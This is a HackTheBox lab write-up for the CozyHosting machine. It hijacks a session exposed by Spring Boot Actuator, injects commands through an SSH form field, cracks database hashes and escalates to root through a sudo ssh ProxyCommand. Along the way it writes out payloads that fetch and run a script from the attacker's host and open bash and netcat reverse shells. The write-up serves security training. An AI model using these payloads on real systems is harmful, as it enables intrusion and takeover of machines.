---
description: >-
  CozyHosting HackTheBox Easy Linux machine writeup covering Spring Boot
  Actuator session disclosure, command injection, PostgreSQL credential
  recovery, SSH access, and sudo SSH privilege escalation.
icon: linux
---

# CozyHosting HackTheBox Writeup: Spring Boot Session Hijacking and SSH Sudo Abuse

{% embed url="https://app.hackthebox.com/machines/CozyHosting" %}

{% hint style="warning" %}
**Skills:**

* Spring Boot Actuator enumeration and session hijacking
* OS command injection with `${IFS}` space bypass
* Java JAR analysis and PostgreSQL enumeration
* SSH sudo privilege escalation
{% endhint %}

## Reconnaissance

Create a workspace for scan results, web content, scripts, and exploits. The target is `10.129.229.88`.

```bash
ping -c 1 10.129.229.88

mkdir {nmap,content,script,exploit}
```

<figure><img src="../../.gitbook/assets/image (3277).png" alt="Workspace creation and connectivity check"><figcaption></figcaption></figure>

Run a full TCP scan to identify open ports.

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.229.88 -oG allPorts
```

Ports `22` and `80` are open.

<figure><img src="../../.gitbook/assets/image (3289).png" alt="Nmap full TCP scan results"><figcaption></figcaption></figure>

Enumerate the exposed services and their versions.

```bash
nmap -sCV -p22,80 10.129.229.88 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (3292).png" alt="Nmap service scan results"><figcaption></figcaption></figure>

Add the application hostname to `/etc/hosts`.

```bash
echo '10.129.229.88 cozyhosting.htb' >> /etc/hosts
```

The web service is available on port `80`.

<figure><img src="../../.gitbook/assets/image (3314).png" alt="CozyHosting web application"><figcaption></figcaption></figure>

The application uses Java and Spring Boot.

<figure><img src="../../.gitbook/assets/image (3315).png" alt="Application technology identification"><figcaption></figcaption></figure>

Spring Boot applications often expose Actuator endpoints. Use the Java Spring Boot wordlist to enumerate them.

```bash
gobuster dir -w /usr/share/seclists/Discovery/Web-Content/Programming-Language-Specific/Java-Spring-Boot.txt -u http://cozyhosting.htb/ -t 100 --xl 0
```

The scan identifies several Actuator endpoints.

```
actuator             (Status: 200) [Size: 634]
actuator/env/lang    (Status: 200) [Size: 487]
actuator/env         (Status: 200) [Size: 4957]
actuator/env/home    (Status: 200) [Size: 487]
actuator/env/path    (Status: 200) [Size: 487]
actuator/sessions    (Status: 200) [Size: 98]
admin                (Status: 401) [Size: 97]
actuator/health      (Status: 200) [Size: 15]
actuator/beans       (Status: 200) [Size: 127224]
actuator/mappings    (Status: 200) [Size: 9938]
```

The `/actuator` endpoint returns the available links.

```json
{
   "_links":{
      "self":{
         "href":"http://localhost:8080/actuator",
         "templated":false
      },
      "sessions":{
         "href":"http://localhost:8080/actuator/sessions",
         "templated":false
      },
      "beans":{
         "href":"http://localhost:8080/actuator/beans",
         "templated":false
      },
      "health":{
         "href":"http://localhost:8080/actuator/health",
         "templated":false
      },
      "health-path":{
         "href":"http://localhost:8080/actuator/health/{*path}",
         "templated":true
      },
      "env":{
         "href":"http://localhost:8080/actuator/env",
         "templated":false
      },
      "env-toMatch":{
         "href":"http://localhost:8080/actuator/env/{toMatch}",
         "templated":true
      },
      "mappings":{
         "href":"http://localhost:8080/actuator/mappings",
         "templated":false
      }
   }
}
```

<figure><img src="../../.gitbook/assets/image (3316).png" alt="Spring Boot Actuator response"><figcaption></figcaption></figure>

The session endpoint discloses active session identifiers. One belongs to `kanderson`.

```json
{
  "2B14AFF0C992B29DC6EA196F4B9B1AB7":"UNAUTHORIZED",
  "9570CBB231EFF6A00ACE054AA954FD03":"UNAUTHORIZED",
  "6053EEC7CA629E0F5D42C9C7AE737064":"kanderson"
}
```

## Initial access

### Hijack the `kanderson` session

Replace the browser session cookie with the session ID assigned to `kanderson`.

<figure><img src="../../.gitbook/assets/image (3318).png" alt="Replacing the session cookie"><figcaption></figcaption></figure>

The application now authenticates the session as `kanderson`.

<figure><img src="../../.gitbook/assets/image (3329).png" alt="Authenticated CozyHosting dashboard"><figcaption></figcaption></figure>

The dashboard includes an **Include Host into Automatic Patching** form. It adds a host to SSH authorized keys.

<figure><img src="../../.gitbook/assets/image (3330).png" alt="Automatic patching form"><figcaption></figcaption></figure>

Submit `127.0.0.1` as the hostname and leave the username empty.

```
Hostname: 127.0.0.1
Username:
```

The application returns an SSH usage error.

> usage: ssh \[-46AaCfGgKkMNnqsTtVvXxYy] \[-B bind\_interface] \[-b bind\_address] \[-c cipher\_spec] \[-D \[bind\_address:]port] \[-E log\_file] \[-e escape\_char] \[-F configfile] \[-I pkcs11] \[-i identity\_file] \[-J \[user@]host\[:port]] \[-L address] \[-l login\_name] \[-m mac\_spec] \[-O ctl\_cmd] \[-o option] \[-p port] \[-Q query\_option] \[-R address] \[-S ctl\_path] \[-W host:port] \[-w local\_tun\[:remote\_tun]] destination \[command \[argument ...]]

<figure><img src="../../.gitbook/assets/image (3331).png" alt="SSH usage error"><figcaption></figcaption></figure>

This confirms that the backend constructs an `ssh` command from the supplied values. Test the username field for command injection.

```bash
jordan;ping -c 1 10.10.15.2
```

The direct test does not show output. Start a web server to verify blind command execution.

```bash
python3 -m http.server
```

Use `${IFS}` to avoid literal spaces, then append the injected command to the username.

```bash
jordan;curl${IFS}http://10.10.15.2:8000/hacked
```

The web server receives the request, confirming command execution.

<figure><img src="../../.gitbook/assets/image (3336).png" alt="HTTP callback confirming command injection"><figcaption></figcaption></figure>

### Obtain a reverse shell

Create `shell.sh` with a Bash reverse shell. Replace the IP address with your VPN address.

```bash
#!/bin/bash
bash -i >& /dev/tcp/10.10.15.2/4444 0>&1
```

Serve the script from the current directory.

```bash
python3 -m http.server 80
```

Start a listener.

```bash
nc -nvlp 4444
```

Download the script to `/tmp` through the command injection.

```bash
jordan;curl${IFS}-L${IFS}-o${IFS}/tmp/shell.sh${IFS}http://10.10.15.2/shell.sh
```

<figure><img src="../../.gitbook/assets/image (3337).png" alt="Downloading the reverse shell"><figcaption></figcaption></figure>

Make the script executable.

```bash
jordan;chmod${IFS}+x${IFS}/tmp/shell.sh
```

Execute it to receive a shell.

```bash
jordan;bash${IFS}/tmp/shell.sh
```

<figure><img src="../../.gitbook/assets/image (3338).png" alt="Initial reverse shell"><figcaption></figcaption></figure>

Upgrade the shell to an interactive TTY.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then press Ctrl+Z.
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Recover application credentials

The host contains `cloudhosting-0.0.1.jar`. Download it, then decompile it with `jadx`.

```bash
jadx -d ./codigo_cloudhosting cloudhosting-0.0.1.jar
```

<figure><img src="../../.gitbook/assets/image (3340).png" alt="Decompiled cloudhosting JAR"><figcaption></figcaption></figure>

Look for `application.properties` or `application.yml`, which commonly store application credentials.

```bash
tree | grep application
```

The archive contains `BOOT-INF/classes/application.properties`.

```
── BOOT-INF/
│   ├── classes/
│   │   ├── application.properties
```

<figure><img src="../../.gitbook/assets/image (3341).png" alt="application.properties location"><figcaption></figcaption></figure>

The configuration file contains PostgreSQL credentials.

```properties
server.address=127.0.0.1
server.servlet.session.timeout=5m
management.endpoints.web.exposure.include=health,beans,env,sessions,mappings
management.endpoint.sessions.enabled = true
spring.datasource.driver-class-name=org.postgresql.Driver
spring.jpa.database-platform=org.hibernate.dialect.PostgreSQLDialect
spring.jpa.hibernate.ddl-auto=none
spring.jpa.database=POSTGRESQL
spring.datasource.platform=postgres
spring.datasource.url=jdbc:postgresql://localhost:5432/cozyhosting
spring.datasource.username=postgres
spring.datasource.password=Vg&nvzAQ7XxR
```

<figure><img src="../../.gitbook/assets/image (3343).png" alt="PostgreSQL credentials in configuration"><figcaption></figcaption></figure>

Connect to the local PostgreSQL instance.

```bash
psql -h localhost -U postgres
```

<figure><img src="../../.gitbook/assets/image (3344).png" alt="PostgreSQL connection"><figcaption></figcaption></figure>

List the databases.

```sql
SELECT datname FROM pg_database;
```

The instance contains the following databases:

* `postgres`
* `cozyhosting`
* `template1`
* `template0`

Connect to `cozyhosting` and list its tables.

```sql
\c cozyhosting;

\dt;
```

The `hosts` and `users` tables are present.

```
 Schema | Name  | Type  | Owner
--------+-------+-------+----------
 public | hosts | table | postgres
 public | users | table | postgres
```

Query the users table.

```sql
select * from users;
```

The table contains two BCrypt hashes.

```
kanderson | $2a$10$E/Vcd9ecflmPudWeLSEIv.cvK6QjxjWlWXpij1NVNV3Mm6eH58zim | User
admin | $2a$10$SpKYdHLB0FOaT7n3x72wtuS0yR8uqqbNNpIPjUb2MZib3H9kVO8dm | Admin
```

<figure><img src="../../.gitbook/assets/image (3345).png" alt="Database user hashes"><figcaption></figcaption></figure>

Crack the hashes with John the Ripper.

```bash
john --wordlist=`fzf-wordlists` hash
```

One password is recovered: `manchesterunited`.

<figure><img src="../../.gitbook/assets/image (3346).png" alt="Cracked password"><figcaption></figcaption></figure>

The PostgreSQL account can also execute operating-system commands through `COPY ... FROM PROGRAM`.

```sql
CREATE TEMP TABLE audit_exec(output text);
COPY audit_exec FROM PROGRAM 'id';
SELECT * FROM audit_exec;
DROP TABLE audit_exec;
```

<figure><img src="../../.gitbook/assets/image (3347).png" alt="PostgreSQL command execution"><figcaption></figcaption></figure>

Start a listener for a shell as `postgres`.

```bash
rlwrap nc -nvlp 1234
```

Execute the following command from PostgreSQL.

```sql
COPY shell FROM PROGRAM 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.15.2 1234 >/tmp/f';
```

This returns a shell as `postgres`.

<figure><img src="../../.gitbook/assets/image (3348).png" alt="PostgreSQL reverse shell"><figcaption></figcaption></figure>

## Privilege escalation

### SSH access as `josh`

The recovered password also works for the local user `josh`. Connect over SSH and retrieve the user flag.

```bash
ssh josh@10.129.229.88
```

<figure><img src="../../.gitbook/assets/image (3332).png" alt="SSH access as josh"><figcaption></figcaption></figure>

Check the user's sudo permissions.

```bash
sudo -l
```

The output allows `josh` to run `/usr/bin/ssh` as `root` with arbitrary arguments.

```
(root) /usr/bin/ssh *
```

<figure><img src="../../.gitbook/assets/image (3333).png" alt="Sudo permission for SSH"><figcaption></figcaption></figure>

Use the [GTFOBins SSH technique](https://gtfobins.org/gtfobins/ssh/) to execute a root shell through `ProxyCommand`.

{% embed url="https://gtfobins.org/gtfobins/ssh/" %}

```bash
sudo ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

The command returns a shell as `root`. Retrieve the root flag.

<figure><img src="../../.gitbook/assets/image (3334).png" alt="Root shell and root flag"><figcaption></figcaption></figure>
